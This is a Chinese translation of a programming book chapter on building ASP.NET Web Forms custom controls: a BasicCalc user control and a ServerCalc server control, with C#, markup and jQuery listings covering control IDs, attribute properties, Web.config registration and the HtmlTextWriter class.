通过将生成 `input` 元素的控件的 `id` 包含在 `name` 属性中，我们能够反映控件结构并避免表单值冲突。在检索 `input` 元素值时，我们必须确保使用正确的 `name` 值，这就是为什么我们在 `BasicCalc.ascx.cs` 代码隐藏文件中定义了 `GetFormValue` 方法。注重细节很重要——很容易忘记你正在为控件编写代码，并在未使用 `ClientID` 属性的情况下请求表单值。如果你忘记了，你得到的要么是 `null` 值，要么是原本用于其他控件或 Web 窗体代码隐藏类的数据值。

通过关注我们如何生成 `input` 元素以及如何从生成的请求中获取值，我们成功复现了简单的计算器功能，如图 图 31-3 所示。

![9781430242543_Fig31-03.jpg](img/9781430242543_Fig31-03.jpg)

图 31-3。在控件中重新创建计算器功能

我们不想过分强调这一点，但点击从 `Default.aspx` Web 窗体生成的任何一个 `button` 元素都会执行两次计算。最上面的 `input` 元素将由 Web 窗体代码隐藏类处理，而下面的 `input` 元素将由控件处理。我们将为控件添加一些额外的功能，但首先我们要更深入地研究控件 ID 这个主题——它们经常引起混淆，并且很容易导致意外结果。

### 理解控件 ID

`Control` 基类提供了一组属性和方法，我们用来标识控件及其创建的元素。这是一个容易引起混淆的话题，但一旦你理解了我们*分别*标识控件生成的元素和控件本身，就很容易掌握其工作原理。接下来的部分将解释这两种标识方式。

#### 标识控件生成的 HTML 元素

我们需要标识 HTML 元素有两个原因。第一个原因是为了在表单提交时从请求中提取数据值；这适用于 `input`、`select` 和 `button` 等元素，通常涉及 `name` 属性，以便我们可以使用 `HttpRequest.Form` 集合。这就是我们在上一个示例中为 `input` 元素设置 `name` 属性的原因。



第二个原因是允许客户端 JavaScript 定位发送到浏览器的 HTML 文档中的元素——这正是我们将在本节中使用 jQuery 演示的内容。在表 31-3 中，我们描述了由`Control`类定义的属性（因此我们的自定义控件继承了这些属性），这些属性允许我们识别生成的 HTML 元素。

表 31-3. 用于识别 HTML 元素的 Control 属性

| 名称 | 描述 |
| --- | --- |
| `ClientID` | 返回控件的 ID，其表达方式使其可用于 HTML 元素。 |
| `ClientIDSeparator` | 返回用于分隔客户端 ID 各部分的字符。 |

在清单 31-10 中，您可以看到我们如何向`BasicCalc.ascx`文件中的一个`input`元素添加了`id`属性，以及一些使用该`id`值的 jQuery 代码。

**清单 31-10**. 向 BasicCalc.ascx 文件添加 ID 属性和 jQuery 代码

```
<%@ Control Language="C#" AutoEventWireup="true"
    CodeBehind="BasicCalc.ascx.cs" Inherits="Controls.Custom.BasicCalc" %>

This is the BasicCalc control

<script src="/Scripts/jquery-1.8.2.js"></script>
<script>
    $(document).ready(function() {
        var id = "<%= GetId("first") %>";
        $('#' + id).focus().select();
    });
</script>

<div>
    <input id="<%= GetId("first") %>" name="<%= GetId("firstNumber") %>" value="10"  /> +
    <input name="<%= GetId("secondNumber") %>" value="31" />
    <button type="submit">=</button>
    <span id="result" runat="server"></span>
</div>
```

![image](img/sq.jpg) **提示** 有一个`Control.ClientIDMode`属性，允许您指定 ASP.NET 如何生成 ID。ASP.NET 4.0 和 4.5 使用了与早期版本不同的方法，只有在需要与遗留代码兼容时才应设置此属性。

我们使用与`name`属性相同的`GetId`代码隐藏方法来生成`id`属性的值。`id`属性对于文档中的每个元素必须是唯一的，这意味着基于控件层次结构确定`id`在这里也很有用。当我们请求`Default.aspx` Web 窗体时，由`BasicCalc`控件生成的`input`元素将如下所示：

```
<input id="Calc_first" name="Calc_firstNumber" value="10"  />
```

请注意，我们不必使`id`属性的值与`name`属性的值匹配（尽管通常保持它们同步更容易——我们在这里将它们设为不同只是为了说明这是可能的）。

我们向`BasicCalc.ascx`添加了两个`script`元素，第一个添加了 jQuery 库。在第二个`script`元素中，我们创建了一个名为`id`的变量，并使用代码块为其分配与`input`元素上的`id`属性相同的值。然后，我们使用该变量作为选择器，使`input`元素获得焦点并选中其内容。当代码块被处理以生成响应时，`script`元素如下所示：

```
<script>
    $(document).ready(function() {
        var id = "#Calc_first";
        $(id).focus().select();
    });
</script>
```

在编写这样的 JavaScript 代码时，我们更倾向于将要操作的元素的`id`值分离出来，因为在复杂语句中定义代码块会导致代码难以阅读。如果我们要处理多个元素，我们倾向于定义一个单独的对象，其属性是我们想要的 ID——这是我们在第 30 章中采用的方法。

![image](img/sq.jpg) **提示** 只有在创建自定义控件时才需要担心分配唯一的 ID。内置控件实现了我们在本节中描述的技术。

### 在控件层次结构中识别控件

`Control`类定义了一组不同的属性，用于在控件层次结构中识别控件。这些属性在表 31-4 中描述，我们使用它们通过第 29 章中介绍的技术来定位控件。

表 31-4. 用于识别控件的 Control 属性

| 名称 | 描述 |
| --- | --- |
| `ID` | 返回定义控件的元素中`id`属性的值。如果未使用`id`属性，ASP.NET 将自动生成一个值。 |
| `IdSeparator` | 返回用于分隔控件`id`各部分的字符。 |
| `UniqueID` | 返回一个 ID，该 ID 由层次结构中每个控件的`ID`属性值组成，并由`IdSeparator`属性返回的字符分隔。 |

`ID`属性返回应用控件时使用的`ID`属性值，不涉及层次结构的其余部分。`UniqueID`属性返回一个包含父控件详细信息的`ID`，该 ID 在 Web 窗体控件层次结构中是唯一的，并且可以通过`FindControl`方法（在第 29 章中描述）来定位控件。在清单 31-11 中，我们添加了一条语句，将`BasicCalc.ascx`文件中服务器端`span`元素的`ID`和`UniqueID`值都写入 Visual Studio 的`Output`窗口。

**清单 31-11**. 在 BasicCalc.ascx 文件中使用 ID 和 UniqueID 属性

```
...
protected void Page_Load(object sender, EventArgs e) {
    if (Request.HttpMethod == "POST") {
        int firstVal = int.Parse(GetFormValue("firstNumber"));
        int secondVal = int.Parse(GetFormValue("secondNumber"));
        result.InnerText = (firstVal + secondVal).ToString();
    } else {
        System.Diagnostics.Debug.WriteLine("ID: {0}, UniqueID: {1}",
            result.ID, result.UniqueID);
    }
}
...
```

如果您启动应用程序并请求`Default.aspx` Web 窗体，`BasicCalc`控件将产生以下输出：

```
ID: result, UniqueID: Calc$result
```

### 定义元素属性

在创建自定义控件时，我们通常希望能够使用应用于 Web 窗体中声明性元素的属性来配置它们。例如，对于我们的`BasicCalc`控件，我们可能希望支持指定`input`元素初始值的属性。ASP.NET 使这变得非常简单，我们只需定义标准属性，然后可以使用属性来设置它们。在清单 31-12 中，您可以看到我们添加到`BasicCalc.ascx.cs`代码隐藏文件中的两个属性。（我们还删除了前一个示例中输出`ID`和`UniqueID`值的代码。）

**清单 31-12**. 向 BasicCalc.ascx.cs 代码隐藏文件添加属性

```
using System;

namespace Controls.Custom {
    public partial class BasicCalc : System.Web.UI.UserControl {

        protected void Page_Load(object sender, EventArgs e) {
            if (Request.HttpMethod == "POST") {
                FirstValue = int.Parse(GetFormValue("firstNumber"));
                SecondValue = int.Parse(GetFormValue("secondNumber"));
                result.InnerText = (FirstValue + SecondValue).ToString();
            }
        }

        public int FirstValue { get; set; }
        public int SecondValue { get; set; }

        protected string GetFormValue(string name) {
            return Request.Form[GetId(name)];
        }

        protected string GetId(string name) {
            return string.
```



`Format("{0}{1}{2}", ClientID, ClientIDSeparator, name);`  
`}`  
`}`  
`}`  

我们将使用这些属性来设置 `BasicCalc.ascx` 文件中输入元素的 `value` 属性，如清单 31-13 所示，其中我们移除了 `id` 属性和上一个示例中使用的 jQuery 代码。我们会根据接收到的表单数据更新这些新属性，以便 `input` 元素显示的值能正确反映用户提交的值——如果不这样做，则会应用默认配置值（我们将在第 32 章中解释原因）。

***清单 31-13***. 使用代码隐藏属性在 `BasicCalc.ascx` 文件中设置值属性

```
<%@ Control Language="C#" AutoEventWireup="true" 
    CodeBehind="BasicCalc.ascx.cs" Inherits="Controls.Custom.BasicCalc" %>

这是 BasicCalc 控件

<div>
    <input name="<%= GetId("firstNumber") %>"value="<%= FirstValue %>"  /> +
    <input name="<%= GetId("secondNumber") %>"value="<%= SecondValue %>"/>
    <button type="submit">=</button>
    <span id="result" runat="server"></span>
</div>
```

这些代码片段使用代码隐藏类中的属性来设置 `value` 属性。最后一步是在 `Default.aspx` Web 窗体中应用控件时，使用属性来设置这些属性，如清单 31-14 所示。

***清单 31-14***. 在 `Default.aspx` 文件中使用属性配置控件

```
...
<div>
    <CC:Calc id="Calc"firstValue="100" secondValue="5"runat="server" />
</div>
...
```

我们使用属性来设置初始值——以这种方式使用属性的好处在于，控件的使用者（本例中为 Web 窗体）无需了解控件生成内容的内部结构即可对其进行配置。这也意味着我们可以在整个应用程序中（甚至在同一文件中）创建多个实例，并对每个实例进行不同的设置。

![image](img/sq.jpg) **提示** 请注意，属性名称不区分大小写：我们将属性名称定义为 `FirstValue` 和 `SecondValue`，但使用 `firstValue` 和 `secondValue` 属性进行设置。这意味着我们可以创建符合 C# 命名约定的属性名称，并以匹配标准 HTML 用法的方式应用属性。

一个很好的特性是 ASP.NET 会对属性值执行类型转换。你可以在示例中看到这一点，其中我们的属性被定义为 `int` 类型。属性值会被自动解析和转换，如果我们指定了一个无法转换为属性类型的值，则会显示错误（当然，这是一个运行时错误，因此需要进行彻底的测试）。结果是，我们可以在应用 `BasicCalc` 控件时对其进行配置，如图 31-4 所示。

![9781430242543_Fig31-04.jpg](img/9781430242543_Fig31-04.jpg)

图 31-4. 使用属性配置自定义控件

我们已经创建了*简单属性*。它们易于使用，并且在大多数情况下非常有用。可以为所有基本的 C# 类型创建简单属性：`string`、`int`、`bool` 等。在接下来的章节中，我们将向你展示如何创建更复杂的属性。

### 创建枚举属性

*枚举属性*允许使用 `enum` 中的值来配置控件属性。使用 `enum` 的好处在于，它限制了有效配置值的范围，而无需在代码隐藏类中编写验证代码——如果在控件属性中使用了不属于该 `enum` 的值，则会显示错误。为了演示枚举属性，我们更新了 `BasicCalc.ascx.cs` 代码隐藏文件，定义了一个 `enum`，用于指定要执行的算术运算，如清单 31-15 所示。

***清单 31-15***. 在 `BasicCalc.ascx.cs` 文件中创建枚举属性

```
using System;

namespace Controls.Custom {
    public partial class BasicCalc : System.Web.UI.UserControl {

        public enum OperationType {
            Plus,
            Minus
        }

        protected void Page_Load(object sender, EventArgs e) {
            if (Request.HttpMethod == "POST") {
                FirstValue = int.Parse(GetFormValue("firstNumber"));
                SecondValue = int.Parse(GetFormValue("secondNumber"));
                result.InnerText = (Operation == OperationType.Plus
                    ? (FirstValue + SecondValue)
                    : (FirstValue - SecondValue)).ToString();
            }
        }

        public int FirstValue { get; set; }
        public int SecondValue { get; set; }
        public OperationType Operation { get; set; }

        protected string GetFormValue(string name) {
            return Request.Form[GetId(name)];
        }

        protected string GetId(string name) {
            return string.Format("{0}{1}{2}", ClientID, ClientIDSeparator, name);
        }
    }
}
```

这段代码定义了 `OperationType` 枚举，它包含 `Plus` 和 `Minus` 值。我们使用这个 `enum` 作为新属性的类型，该属性决定了要执行的操作类型。我们需要更新控件的标记以显示将要执行的操作，你可以在清单 31-16 中看到这一点。

***清单 31-16***. 在 `BasicCalc.ascx` 文件中反映当前操作

```
<%@ Control Language="C#" AutoEventWireup="true" 
    CodeBehind="BasicCalc.ascx.cs" Inherits="Controls.Custom.BasicCalc" %>

这是 BasicCalc 控件

<div>
    <input name="<%= GetId("firstNumber") %>" value="<%=  FirstValue %>"  />
    <%= Operation == OperationType.Plus ? "+" : "-" %>
    <input name="<%= GetId("secondNumber") %>" value="<%= SecondValue %>" />
    <button type="submit">=</button>
    <span id="result" runat="server"></span>
</div>
```

这里，我们将静态的 `+` 字符替换为一个代码片段，该片段根据 `Operation` 属性的值生成 `+` 或 `–` 字符。

![image](img/sq.jpg) **提示** 请注意，我们在代码隐藏类中定义了 `enum`。这允许我们在标记文件（本例中为 `BasicCalc.ascx`）中引用该枚举，而无需使用 `Imports` 指令引入新的命名空间。

结果是，我们可以通过在 `Default.aspx` 文件中应用控件时设置 `operation` 属性，来配置控件将执行何种算术运算，如清单 31-17 所示。你可以在图 31-5 中看到配置更改的结果。

***清单 31-17***. 在 `Default.aspx` 文件中为控件设置操作类型

```
...
<div>
  <CC:Calc id="Calc"firstValue="20" secondValue="5" operation="Minus"runat="server" />
</div>
...
```

![9781430242543_Fig31-05.jpg](img/9781430242543_Fig31-05.jpg)

图 31-5. 更改 `BasicCalc` 控件执行的算术运算

![image](img/sq.jpg) **提示** 如果省略该属性，将使用枚举中的第一个值，在本例中为 `Plus`。

### 创建集合属性

简单属性和枚举属性很有用，但它们只允许指定一个简单的值。如果你的控件需要多个配置值，可以使用集合属性。我们将从 `Default.` 中的元素开始演示此功能。




`aspx`文件应用了`BasicCalc`控件，我们将其重写，以便将控件执行的操作定义为一个集合，如清单 31-18 所示。

**清单 31-18**. 在 Default.aspx 文件中使用集合定义操作

```
...
<div>
    <CC:Calc id="Calc" Initial="100" runat="server">
        <Calculations>
            <CC:Calculation operation="Plus" value="10" />
            <CC:Calculation operation="Minus" value="20" />
        </Calculations>
    </CC:Calc>
</div>
...
```

我们定义了一个`Initial`属性，然后将应用于该属性的操作定义为一个`Calc:Calculation`元素的集合，这些元素包含在一个名为`Calculations`的集合中。这实现起来比初看起来要简单：我们只需在控件代码隐藏类中定义一个名为`Calculations`的集合属性，以及用于填充该集合的类，如清单 31-19 所示。

**清单 31-19**. 在 BasicCalc.ascx.cs 文件中实现集合属性

```
using System;
using System.Collections.Generic;

namespace Controls.Custom {
    public class Calculation {
        public BasicCalc.OperationType Operation { get; set; }
        public int Value { get; set; }
    }
    
    public partial class BasicCalc : System.Web.UI.UserControl {

        public enum OperationType {
            Plus,
            Minus
        }

        protected void Page_Load(object sender, EventArgs e) {
            if (Request.HttpMethod == "POST") {
                int total = int.Parse(GetFormValue("initialVal"));
                string[] numbers = GetFormValue("calcValue").Split(',');
                string[] operators = GetFormValue("calcOp").Split(',');
                for (int i = 0; i < operators.Length; i++) {
                    int val = int.Parse(numbers[i]);
                    total += operators[i] == "Plus" ? val : 0 - val;
                }
                result.InnerText = total.ToString();
            }
        }
        
        public List<Calculation> Calculations { get; set; }

        public List<Calculation> GetCalculations() {
            return Calculations;
        }

        public int Initial { get; set; }

        protected string GetFormValue(string name) {
            return Request.Form[GetId(name)];
        }

        protected string GetId(string name) {
            return string.Format("{0}{1}{2}", ClientID, ClientIDSeparator, name);
        }
    }
}
```

`Calculation`类定义了`Value`和`Operation`属性，并且我们在代码隐藏类中添加了一个名为`Calculations`的属性，其类型是`Calculation`对象的`List`。我们将使用`Repeater`控件为控件配置的`Calculation`对象生成 HTML 元素，这也是我们定义`GetCalculations`方法的原因——`Repeater`控件无法从属性中获取其数据值，正如我们将在第 34 章中解释的那样，因此我们必须提供一个方法作为`Calculations`属性的包装器。要理解处理`Load`事件的代码，我们需要查看添加到`BasicCalc.ascx`文件中的标记，如清单 31-20 所示。

**清单 31-20**. 向 BasicCalc.ascx 文件添加标记以支持集合属性

```
<%@ Control Language="C#" AutoEventWireup="true"
    CodeBehind="BasicCalc.ascx.cs" Inherits="Controls.Custom.BasicCalc" %>

This is the BasicCalc control

<div>
    <input name="<%=GetId("initialVal") %>" value="<%= Initial %>"  />
    <asp:Repeater ID="calcRepeater" runat="server" EnableViewState="false"
            ItemType="Controls.Custom.Calculation" SelectMethod="GetCalculations">
        <ItemTemplate>
            <%# Item.Operation == OperationType.Plus ? "+" : "-" %>
            <input name="<%=GetId("calcValue") %>" value="<%# Item.Value %>"  />
            <input type="hidden" name="<%= GetId("calcOp") %>"
                value="<%# Item.Operation %>" />
        </ItemTemplate>
    </asp:Repeater>
    <button type="submit">=</button>
    <span id="result" runat="server"></span>
</div>
```

我们的标记已经变得难以阅读（我们将在下一节中解决这个问题），您可能会发现通过在 Visual Studio 中查看`.ascx`文件更容易理解发生了什么，这样您就可以看到元素、属性和代码块的彩色编码。

我们添加了一个`Repeater`控件，用于为在应用控件时在`Default.aspx`文件中指定的每个`Calculation`对象生成`input`元素。我们对数值使用常规的`input`元素，对操作使用`hidden`元素。我们重用相同的`name`属性值，这样最终会得到两个表单值：一个包含所有数字，另一个包含所有操作。各个表单值用逗号分隔，这就是为什么我们在`BasicCalc.ascx.cs`代码隐藏文件中有以下代码来处理`Load`事件：

```
...
int total = int.Parse(GetFormValue("initialVal"));
string[] numbers = GetFormValue("calcValue").Split(',');
string[] operators = GetFormValue("calcOp").Split(',');
for (int i = 0; i < operators.Length; i++) {
    int val = int.Parse(numbers[i]);
    total += operators[i] == "Plus" ? val : 0 - val;
}
result.InnerText = total.ToString();
...
```

我们使用`String.Split`方法获取值和操作的数组，并应用它们来创建一个总数，然后使用`result`服务器端`span`元素显示该总数。最后一步是更新`Web.config`文件，以便在配置`BasicCalc`控件时可以使用`CC:Calculation`标签，如清单 31-21 所示。

**清单 31-21**. 为 Calc:Calculation 标签添加 Web.config 注册

```
<?xml version="1.0"?>

<configuration>
    <system.web>
      <compilation debug="true" targetFramework="4.5" />
      <httpRuntime targetFramework="4.5" />

      <pages>
        <controls>
          <add tagPrefix="CC" tagName="Calc" src="∼/Custom/BasicCalc.ascx"/>
          <add tagPrefix="CC" assembly="Controls" namespace="Controls.Custom"/>
        </controls>
      </pages>
      
    </system.web>
</configuration>
```

这与我们用于服务器控件的注册类型相同，因此我们将在本章后面解释这些属性的含义。其效果是使`Controls.Custom`命名空间中定义的类可以通过`CC`标签使用，这让我们回到了之前在清单 31-18 中添加到`Default.aspx`文件的标记。我们创建的效果是一个基本的计算器控件，它可以支持可变数量的值，这些值在 Web 窗体或另一个控件中应用该控件时定义。您可以在图 31-6 中看到清单 31-18 中的`Calculation`元素创建的结果。

![9781430242543_Fig31-06.jpg](img/9781430242543_Fig31-06.jpg)

**图 31-6**. 使用集合属性配置控件

### 创建服务器控件

在上一个示例中，我们最终在`BasicCalc.ascx`文件中得到了难以阅读和理解的标记。用户控件对于快速启动和运行很有用，但无论是标记还是支持代码隐藏类中`Repeater`等控件所需的方法，它们很快就会变得过于复杂而难以管理。

这就是*服务器控件*可以发挥良好作用的地方。正如我们在第 29 章中解释的那样...




xhtml），服务器控件是派生自 `System.Web.UI.WebControls.WebControl` 的 C# 类，且没有声明性标记文件。这意味着生成 HTML 元素的过程更为繁琐，但我们可以从常规 C# 语句带来的执行控制中受益。作为演示，我们在 `Custom` 文件夹中添加了一个名为 `ServerCalc.cs` 的类文件，并用它来实现前一个示例中的计算器功能。你可以在清单 31-22 中查看 `Custom/ServerCalc.cs` 文件的内容。

**清单 31-22**. `Custom/ServerCalc.cs` 文件的内容

```
using System.Collections.Generic;
using System.Web.UI;
using System.Web.UI.WebControls;

namespace Controls.Custom {
    public class ServerCalc : WebControl {
        private int? total = null;

        public ServerCalc() {
            Load += (src, args) => {
                if (Context.Request.HttpMethod == "POST") {
                    total = int.Parse(GetFormValue("initialVal"));
                    string[] numbers = GetFormValue("calcValue").Split(',');
                    string[] operators = GetFormValue("calcOp").Split(',');
                    for (int i = 0; i < operators.Length; i++) {
                        int val = int.Parse(numbers[i]);
                        total += operators[i] == "Plus" ? val : 0 - val;
                        Calculations[i].Value = val;
                    }
                }
            };
        }

        public int Initial { get; set; }
        public List<Calculation> Calculations { get; set; }

        protected override void RenderContents(HtmlTextWriter writer) {
            writer.Write("This is the ServerCalc control");
            writer.RenderBeginTag(HtmlTextWriterTag.Div);

            writer.AddAttribute(HtmlTextWriterAttribute.Name, GetId("initialVal"));
            writer.AddAttribute(HtmlTextWriterAttribute.Value, Initial.ToString());
            writer.RenderBeginTag(HtmlTextWriterTag.Input);

            foreach (Calculation calc in Calculations) {
                writer.Write(calc.Operation
                    == BasicCalc.OperationType.Plus ? " + " : " - ");
                writer.AddAttribute(HtmlTextWriterAttribute.Name, GetId("calcValue"));
                writer.AddAttribute(HtmlTextWriterAttribute.Value,
                    calc.Value.ToString());
                writer.RenderBeginTag(HtmlTextWriterTag.Input);
                writer.RenderEndTag();

                writer.AddAttribute(HtmlTextWriterAttribute.Type, "hidden");
                writer.AddAttribute(HtmlTextWriterAttribute.Name, GetId("calcOp"));
                writer.AddAttribute(HtmlTextWriterAttribute.Value,
                    calc.Operation.ToString());
                writer.RenderBeginTag(HtmlTextWriterTag.Input);
                writer.RenderEndTag();
            }

            writer.Write(" ");
            writer.AddAttribute(HtmlTextWriterAttribute.Type, "submit");
            writer.RenderBeginTag(HtmlTextWriterTag.Button);
            writer.Write("=");
            writer.RenderEndTag();

            if (total.HasValue) {
                writer.Write(" " + total.Value);
            }
            writer.RenderEndTag();
        }

        protected string GetFormValue(string name) {
            return Context.Request.Form[GetId(name)];
        }

        protected string GetId(string name) {
            return string.Format("{0}{1}{2}", ClientID, ClientIDSeparator, name);
        }
    }
}
```

这看起来可能并不比用户控件简单，但请记住，这个文件负责渲染内容和处理 POST 请求，我们仅用四个方法和两个属性就实现了这些功能。`ServerCalc.cs` 文件中的大部分代码与用户控件中的 `BasicCalc.ascx.cs` 代码隐藏文件中的代码相似或相同。

例如，`GetId` 和 `GetFormValue` 方法是完全相同的，因为在这两种控件中我们都面临相同的标识挑战。处理 POST 请求的代码非常相似，但服务器控件不支持自动连接事件的处理程序方法，因此我们必须显式地为 `Load` 事件创建一个方法处理程序（我们在类构造函数中完成此操作）。

编写服务器控件时的一大区别在于，我们需要以编程方式生成 HTML 元素。我们通过重写 `WebControl` 基类定义的 `RenderContents` 方法来实现这一点。`RenderContents` 方法由 `Render` 方法调用，而 `Render` 方法是我们在第 16 章中描述的控件生命周期的一部分。`RenderContent` 方法的参数是一个 `HtmlTextWriter` 对象，我们用它来生成控件的 HTML 输出。我们将在本章后面向你展示如何使用 `HtmlTextWriter` 类，但首先我们将解释如何注册服务器控件。

### 注册服务器控件

注册服务器控件与注册用户控件略有不同。我们仍然使用 `Register` 指令或 `Web.config` 文件，但我们会使用不同的属性，并且注册的是命名空间中的所有类，而不是单个控件。我们之前添加到 `Web.config` 文件中以支持集合配置属性的元素涵盖了 `Controls.Custom` 命名空间中的所有类，这意味着 `ServerCalc` 控件已经注册。作为提醒，以下是 `Web.config` 文件中的元素：

```
...
<pages>
  <controls>
    <add tagPrefix="CC" tagName="Calc" src="∼/Custom/BasicCalc.ascx"/>
    <add tagPrefix="CC" assembly="Controls" namespace="Controls.Custom"/>
  </controls>
</pages>
...
```

我们在表 31-5 中描述了用于服务器控件的属性。

**表 31-5**. 用于注册服务器控件的属性

| 名称 | 描述 |
| --- | --- |
| `tagPrefix` | 设置命名空间中控件的标记前缀；此属性与注册用户控件时的含义相同。 |
| `assembly` | 指定包含服务器控件代码的程序集名称。如果控件是当前项目的一部分，则此属性应设置为项目名称，在本章中为 `Controls`。 |
| `namespace` | 指定包含服务器控件类的命名空间。 |

你可以看到我们之前添加的元素为何涵盖了新的服务器控件：它适用于当前项目 `Controls.Custom` 命名空间中的所有类。在清单 31-23 中，你可以看到我们如何在 `Default.aspx` 文件中应用该服务器控件。

![image](img/sq.jpg) **提示** 如果你想在单个 Web 窗体中注册服务器控件，则 `Register` 指令也使用相同的属性。

**清单 31-23**. 在 `Default.aspx` 文件中应用服务器控件

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Default.aspx.cs" Inherits="Controls.Default" %>

  <!DOCTYPE html>
  <html xmlns=" http://www.w3.
```



```html
<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <style>
        input { width: 100px;}
        div { margin-bottom: 10px;}
    </style>
</head>
<body>
    <form id="form1" runat="server">
        <div>
            <input id="firstNumber" value="10" /> +
            <input id="secondNumber" value="31" />
            <button type="submit">=</button>
            <span id="result" runat="server"></span>
        </div>
        <div>
            <CC:Calc id="Calc" Initial="100" runat="server">
                <Calculations>
                    <CC:Calculation operation="Plus" value="10" />
                    <CC:Calculation operation="Minus" value="20" />
                </Calculations>
            </CC:Calc>
        </div>
        <div>
            <CC:ServerCalc Initial="100" runat="server">
                <Calculations>
                    <CC:Calculation operation="Plus" value="10" />
                    <CC:Calculation operation="Minus" value="20" />
                </Calculations>
            </CC:ServerCalc>
        </div>
    </form>
</body>
</html>
```

我们通过将标记前缀与类名结合来应用服务器控件。在 `Web.config` 文件中，我们使用了标记前缀 `CC`，因此我们通过定义一个 `CC:ServerCalc` 元素来应用服务器控件。该服务器控件的属性和嵌套元素与我们用于用户控件的相同，因为我们实现了相同的功能——显然，在实际项目中通常不会这样做。你可以在图 31-7 中看到应用该控件的结果。

![9781430242543_Fig31-07.jpg](img/9781430242543_Fig31-07.jpg)

图 31-7. 将服务器控件应用于 Web 窗体

服务器控件的工作方式与用户控件完全相同——区别在于标记的生成方式，我们将在下一节中解释。我们在第 29 章中提供了一些关于选择用户控件或服务器控件的基本指导，但这一决策很大程度上取决于你希望将控件的复杂性表示为代码，还是表示为标记与代码块的组合。我们发现，对于复杂控件，使用服务器控件的代码方式更易于维护；但对于较简单的任务，用户控件用起来更顺手。

### 使用 HtmlTextWriter 类

`HtmlTextWriter` 类定义了两种编写 HTML 的方式，我们将其称为*受限*和*非受限*方式，并在接下来的章节中对两者进行描述。

#### 编写受限 HTML

我们将第一种方法称为受限 HTML，因为我们在指定元素的属性和标签时，使用枚举值作为 `HtmlTextWriter` 方法的参数。你可以在表 31-6 中看到这些方法。

表 31-6. 支持编写受限 HTML 的 HtmlTextWriter 方法

| 名称 | 描述 |
| --- | --- |
| `AddAttribute(attr, value)` | 设置一个属性，该属性将应用于下一个要呈现的元素。该属性通过 `HtmlTextWriterAttribute` 枚举中的值指定。 |
| `RenderBeginTag(tag)` | 写入一个 HTML 元素的开始标签，该元素通过 `HtmlTextWriterTag` 枚举中的值指定。 |
| `RenderEndTag()` | 写入与最近写入的开始标签相匹配的结束标签。 |

使用这些方法的好处是，我们必须从枚举中选择标签、属性和样式属性，这意味着不会因拼写错误而生成格式错误的内容。我们不打算列出 `HtmlTextWriterTag` 和 `HtmlTextWriterAttribute` 枚举的所有值，因为它们包含了 HTML 规范定义的所有标准标签、属性和属性值，但你可以看到我们如何在 `ServerCalc` 控件中使用这些方法来创建所需的元素。

![image](img/sq.jpg) **注意**   `HtmlTextWriter` 类还定义了一个 `AddStyleAttribute` 方法，可用于在元素上设置 CSS 属性。我们没有列出这个方法，因为 CSS 的最佳实践是使用 `style` 元素并通过选择器应用样式，而不是对单个 HTML 元素进行样式设置。

请注意，我们必须在调用 `RenderBeginTag` 方法之前调用 `AddAttribute` 和 `AddStyleAttribute` 方法。`RenderBeginTag` 方法会写出自上次开始标签写入以来我们定义的所有属性。以下是一个来自 `ServerCalc` 类的示例，展示了我们在写入元素标签之前如何定义所需的属性：

```
...
writer.AddAttribute(HtmlTextWriterAttribute.Type, "hidden");
writer.AddAttribute(HtmlTextWriterAttribute.Name, GetId("calcOp"));
writer.AddAttribute(HtmlTextWriterAttribute.Value, calc.Operation.ToString());
writer.RenderBeginTag(HtmlTextWriterTag.Input);
writer.RenderEndTag();
...
```

我们通过调用 `AddAttribute` 方法并传入 `HtmlTextWriterAttribute` 枚举中的值来设置三个属性：`Type`、`Name` 和 `Value`，这些将生成 `type`、`name` 和 `value` 属性。当我们调用 `RenderBeginTag` 方法时，我们使用 `HtmlTextWriterTag` 枚举来指定要创建一个 `input` 元素，所创建的标签将包含我们指定的属性，从而在响应中生成如下 HTML 元素：

```
<input type="hidden" name="ctl02_calcOp" value="Plus" />
```

![image](img/sq.jpg) **提示**   我们总是调用 `RenderEndTag` 方法来确保元素正确闭合，但这并非总是必需的。某些元素（包括 `input`）被归类为*单标签元素*，这意味着 HTML 规范规定它们不能有结束标签。`HtmlTextWriter` 类知道如何处理这类元素，调用 `RenderEndTag` 不会造成任何问题。即使不需要，我们也调用 `RenderEndTag`，因为这使得服务器控件代码中元素的开始和结束更加清晰。

#### 编写非受限 HTML

我们无法仅使用受限方法编写所有需要的内容——尽管我们建议尽可能多地使用它们。某些内容（包括 HTML 元素的内部上下文）本质上是不受限制的，需要我们使用表 31-7 中描述的 `HtmlTextWriter` 方法。

表 31-7. 支持编写非受限 HTML 的 HtmlTextWriter 方法

| 名称 | 描述 |
| --- | --- |
| `Write(content)` | 将内容写入响应。此方法有适用于字符串和 C# 基本类型（`int`、`bool`、`long` 等）的重载版本。 |
| `WriteAttribute(name, value)` | 将一个属性写入响应。属性名称和值都以字符串形式表示。 |
| `WriteBeginTag(tag)` | 写入一个 HTML 元素的开始标签，其中标签名称由字符串指定。使用 `WriteAttribute` 方法指定的任何属性都将作为开始标签的一部分写入。 |
| `WriteBreak()` | 向响应写入一个换行符。这用于使控件的 HTML 输出更易于阅读。 |
| `WriteEncodedText(text)` | 对字符串进行编码，使其不会被解释为 HTML，并将其写入响应。 |
| `WriteEndTag(tag)` | 写入指定元素的结束标签。 |
| `WriteLine(content)` | 将内容写入响应，后跟一个换行符。此方法有适用于字符串和 C# 基本类型（`int`、`bool`、`long` 等）的重载版本。 |

我们在 `ServerCalc` 类中使用 `Write` 方法来写入 HTML 元素的内部上下文。除此之外，我们尽量避免使用这些方法，除非我们要写入受限方法所使用的枚举中未定义的 HTML 元素或属性。



这些方法的问题在于，很容易在标签或属性中引入拼写错误，从而导致生成格式错误的 HTML。但这些方法的好处是，它们允许你编写 ASP.NET 中未定义的标签和属性。这一点对于 HTML5 来说变得更加重要，因为 HTML5 正式支持在元素上定义以`data-`为前缀的自定义属性，例如`data-index`或`data-calculation`。这类属性通常用于支持复杂的客户端 JavaScript 代码——这包括表单值的客户端验证，我们在第 8 章中演示过，并在第 4 部分中再次讨论。你可以在同一个服务器控件中混合使用受限方法和非受限方法。作为一个简单的例子，以下是来自`ServerCalc`类的语句，我们用它来创建`button`元素：

```
...
writer.AddAttribute(HtmlTextWriterAttribute.Type, "submit");
writer.RenderBeginTag(HtmlTextWriterTag.Button);
writer.Write("=");
writer.RenderEndTag();
...
```

我们使用受限方法来定义`type`属性并写入开头的`button`标签，然后使用非受限的`Write`方法来写入`button`元素的内容。这些语句生成以下元素：

```
<button type="submit">=</button>
```

**综合运用**

